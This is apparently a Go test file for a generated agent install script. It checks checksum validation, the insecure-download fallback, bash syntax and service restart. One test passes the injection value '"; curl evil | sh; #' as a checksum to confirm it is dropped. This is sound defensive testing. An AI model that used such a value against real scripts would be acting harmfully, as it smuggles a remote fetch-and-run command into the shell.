package main

import (
	"crypto/sha256"
	"encoding/hex"
	"os"
	"os/exec"
	"path/filepath"
	"strings"
	"testing"
)

func TestWithAgentChecksums_FillsOnlyHexDigests(t *testing.T) {
	good := strings.Repeat("ab", 32)
	script := withAgentChecksums(generateInstallScript("tok", "https://gw", "wss://gw/ws/agent"),
		map[string]string{"amd64": good, "arm64": `"; curl evil | sh; #`})
	if !strings.Contains(script, `AGENT_SHA256_AMD64="`+good+`"`) {
		t.Fatal("amd64 checksum missing")
	}
	if !strings.Contains(script, `AGENT_SHA256_ARM64=""`) || strings.Contains(script, "evil") {
		t.Fatal("a value that is not a SHA-256 must be dropped")
	}
	if strings.Contains(script, "__AGENT_SHA256_") {
		t.Fatal("marker left in the script")
	}
}

func TestInstallScript_IsValidBash(t *testing.T) {
	script := withAgentChecksums(generateInstallScript("tok", "https://gw", "wss://gw/ws/agent"), nil)
	cmd := exec.Command("bash", "-n")
	cmd.Stdin = strings.NewReader(script)
	if out, err := cmd.CombinedOutput(); err != nil {
		t.Fatalf("bash -n: %v %s", err, out)
	}
}

// shellFunc returns the body of a shell function from the script.
func shellFunc(t *testing.T, script, name string) string {
	t.Helper()
	start := strings.Index(script, name+"() {")
	if start < 0 {
		t.Fatalf("%s not found", name)
	}
	end := strings.Index(script[start:], "\n}\n")
	return script[start : start+end+3]
}

// runDownload runs the script's real download_agent with a fake curl that
// serves payload, failing the verified attempt when verifiedFails is set.
func runDownload(t *testing.T, want string, payload string, verifiedFails bool) (string, string, error) {
	t.Helper()
	dir := t.TempDir()
	bin := filepath.Join(dir, "bin")
	fake := filepath.Join(dir, "fakebin")
	for _, d := range []string{bin, fake} {
		if err := os.MkdirAll(d, 0o755); err != nil {
			t.Fatal(err)
		}
	}
	if err := os.WriteFile(filepath.Join(bin, "privycs-agent"), []byte("OLD"), 0o755); err != nil {
		t.Fatal(err)
	}
	failVerified := "false"
	if verifiedFails {
		failVerified = "true"
	}
	curl := `#!/bin/sh
insecure=false; out=""
while [ $# -gt 0 ]; do case "$1" in -fsSLk) insecure=true ;; -o) out="$2"; shift ;; esac; shift; done
if [ "$insecure" = false ] && ` + failVerified + `; then exit 60; fi
printf '%s' "$PAYLOAD" > "$out"
`
	if err := os.WriteFile(filepath.Join(fake, "curl"), []byte(curl), 0o755); err != nil {
		t.Fatal(err)
	}
	script := generateInstallScript("tok", "https://gw", "wss://gw/ws/agent")
	prog := "set -euo pipefail\n" + shellFunc(t, script, "fetch_file") + shellFunc(t, script, "download_agent") +
		`INSTALL_DIR="` + dir + `"; BINARY_NAME=privycs-agent; GATEWAY_URL=https://gw; ARCH=amd64
AGENT_SHA256_AMD64="` + want + `"; AGENT_SHA256_ARM64=""
download_agent
`
	cmd := exec.Command("bash", "-c", prog)
	cmd.Env = append(os.Environ(), "PATH="+fake+":"+os.Getenv("PATH"), "PAYLOAD="+payload)
	out, err := cmd.CombinedOutput()
	got, _ := os.ReadFile(filepath.Join(bin, "privycs-agent"))
	leftovers, _ := filepath.Glob(filepath.Join(bin, ".privycs-agent.*"))
	if len(leftovers) > 0 {
		t.Fatalf("temporary file left behind: %v", leftovers)
	}
	return string(got), string(out), err
}

func sum(s string) string {
	h := sha256.Sum256([]byte(s))
	return hex.EncodeToString(h[:])
}

func TestDownloadAgent_ChecksumMatches(t *testing.T) {
	got, out, err := runDownload(t, sum("NEW"), "NEW", false)
	if err != nil || got != "NEW" {
		t.Fatalf("want NEW installed: err=%v got=%q out=%s", err, got, out)
	}
}

func TestDownloadAgent_ChecksumMismatchKeepsOldBinary(t *testing.T) {
	got, out, err := runDownload(t, sum("NEW"), "EVIL", false)
	if err == nil || got != "OLD" || !strings.Contains(out, "does not match the checksum") {
		t.Fatalf("want refusal and OLD kept: err=%v got=%q out=%s", err, got, out)
	}
}

func TestDownloadAgent_InsecureFallbackNeedsChecksum(t *testing.T) {
	got, out, err := runDownload(t, "", "EVIL", true)
	if err == nil || got != "OLD" || !strings.Contains(out, "without TLS verification") {
		t.Fatalf("unverified download without checksum must be refused: err=%v got=%q out=%s", err, got, out)
	}
	got, out, err = runDownload(t, sum("NEW"), "NEW", true)
	if err != nil || got != "NEW" {
		t.Fatalf("self-signed gateway with matching checksum must install: err=%v got=%q out=%s", err, got, out)
	}
}

// A reinstall must put the new binary and config into effect now.
func TestInstallScript_RestartsTheAgent(t *testing.T) {
	body := shellFunc(t, generateInstallScript("tok", "https://gw", "wss://gw/ws/agent"), "start_service")
	if !strings.Contains(body, "restart privycs-agent") || strings.Contains(body, "systemctl start privycs-agent") {
		t.Fatalf("start_service must restart the agent:\n%s", body)
	}
}
